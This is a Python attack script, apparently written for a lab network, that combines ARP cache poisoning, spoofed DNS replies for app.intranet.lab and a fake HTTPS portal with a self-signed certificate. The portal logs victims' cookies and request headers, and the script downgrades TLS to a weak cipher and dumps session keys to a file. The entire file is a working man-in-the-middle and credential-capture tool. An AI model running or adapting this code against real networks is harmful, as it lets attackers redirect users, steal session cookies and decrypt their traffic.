#!/usr/bin/env python3
import argparse
import http.server
import os
import ssl
import subprocess
import threading
import time
from pathlib import Path

from scapy.all import ARP, DNS, DNSQR, DNSRR, Ether, IP, UDP, get_if_hwaddr, sendp, sniff, srp1


CAPTURE_LOG = Path("/tmp/dns-hit.log")
CERT_FILE = Path("/run/lab/phish.crt")
KEY_FILE = Path("/run/lab/phish.key")
KEYLOG_FILE = Path("/tmp/dns-tls.keys")


def resolve_mac(interface, ip):
    # 通过 ARP Request 获取目标主机的 MAC 地址。
    packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
    reply = srp1(packet, iface=interface, timeout=2, verbose=False)
    if reply is None:
        raise SystemExit(f"could not resolve {ip} on {interface}")
    return reply[Ether].src


class PhishHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        print("phish", fmt % args, flush=True)

    def do_GET(self):
        record = (
            f"{self.command} {self.path}\n"
            f"Host: {self.headers.get('Host', '')}\n"
            f"Cookie: {self.headers.get('Cookie', '')}\n"
            f"User-Agent: {self.headers.get('User-Agent', '')}\n"
        )
        with CAPTURE_LOG.open("a", encoding="utf-8") as stream:
            stream.write(record + "\n")
        print("captured TLS request", record.replace("\n", " | "), flush=True)
        body = b"fake intranet portal\nlogin and transfer requests recorded\n"
        self.send_response(200)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


def poison_loop(interface, victim_ip, victim_mac, dns_ip, attacker_mac):
    # 持续声称 DNS 服务器的 IP 对应 attacker 的 MAC。
    packet = (
        Ether(dst=victim_mac, src=attacker_mac)
        / ARP(op=2, psrc=dns_ip, hwsrc=attacker_mac, pdst=victim_ip, hwdst=victim_mac)
    )
    while True:
        sendp(packet, iface=interface, verbose=False)
        time.sleep(1)


def answer(packet, interface, victim_ip, victim_mac, dns_ip, attacker_ip, attacker_mac):
    if IP not in packet or UDP not in packet or DNS not in packet:
        return
    if packet[IP].src != victim_ip or packet[UDP].dport != 53:
        return
    dns = packet[DNS]
    if dns.qd is None:
        return
    qname = dns.qd.qname.decode(errors="replace")
    if "app.intranet.lab" not in qname:
        return
    # 冒充 DNS 服务器，返回指向 attacker 的 A 记录。
    response = (
        Ether(src=attacker_mac, dst=victim_mac)
        / IP(src=dns_ip, dst=victim_ip)
        / UDP(sport=53, dport=packet[UDP].sport)
        / DNS(
            id=dns.id,
            qr=1,
            aa=1,
            rd=dns.rd,
            qd=dns.qd,
            an=DNSRR(rrname=dns.qd.qname, type="A", ttl=30, rdata=attacker_ip),
        )
    )
    sendp(response, iface=interface, verbose=False)
    print(f"spoofed {qname} -> {attacker_ip}", flush=True)


def main():
    parser = argparse.ArgumentParser(description="ARP + DNS spoofing for the lab.")
    parser.add_argument("-i", "--interface", required=True)
    parser.add_argument("--victim", required=True)
    parser.add_argument("--victim-mac", help="optional; resolved automatically when omitted")
    parser.add_argument("--dns-ip", default="10.30.50.53")
    parser.add_argument("--attacker-ip", default="10.30.50.99")
    parser.add_argument("--cert", default=str(CERT_FILE))
    parser.add_argument("--key", default=str(KEY_FILE))
    args = parser.parse_args()

    Path("/run/lab").mkdir(exist_ok=True)
    CAPTURE_LOG.write_text("", encoding="utf-8")
    KEYLOG_FILE.unlink(missing_ok=True)
    subprocess.run(
        [
            "openssl",
            "req",
            "-x509",
            "-newkey",
            "rsa:2048",
            "-nodes",
            "-days",
            "2",
            "-subj",
            "/CN=app.intranet.lab",
            "-addext",
            "subjectAltName=DNS:app.intranet.lab",
            "-keyout",
            args.key,
            "-out",
            args.cert,
        ],
        check=True,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )

    attacker_mac = get_if_hwaddr(args.interface)
    if not args.victim_mac:
        args.victim_mac = resolve_mac(args.interface, args.victim)
    os.system("sysctl -w net.ipv4.ip_forward=0 >/dev/null")
    https_server = http.server.ThreadingHTTPServer(("0.0.0.0", 443), PhishHandler)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(args.cert, args.key)
    context.minimum_version = ssl.TLSVersion.TLSv1_2
    context.maximum_version = ssl.TLSVersion.TLSv1_2
    context.set_ciphers("AES128-SHA:@SECLEVEL=0")
    context.keylog_filename = str(KEYLOG_FILE)
    https_server.socket = context.wrap_socket(https_server.socket, server_side=True)
    threading.Thread(target=https_server.serve_forever, daemon=True).start()
    threading.Thread(
        target=poison_loop,
        args=(args.interface, args.victim, args.victim_mac, args.dns_ip, attacker_mac),
        daemon=True,
    ).start()
    print(f"phishing HTTPS server on {args.attacker_ip}:443; waiting for DNS queries", flush=True)
    sniff(
        iface=args.interface,
        filter=f"udp port 53 and src host {args.victim}",
        prn=lambda packet: answer(
            packet,
            args.interface,
            args.victim,
            args.victim_mac,
            args.dns_ip,
            args.attacker_ip,
            attacker_mac,
        ),
        store=False,
    )


if __name__ == "__main__":
    main()
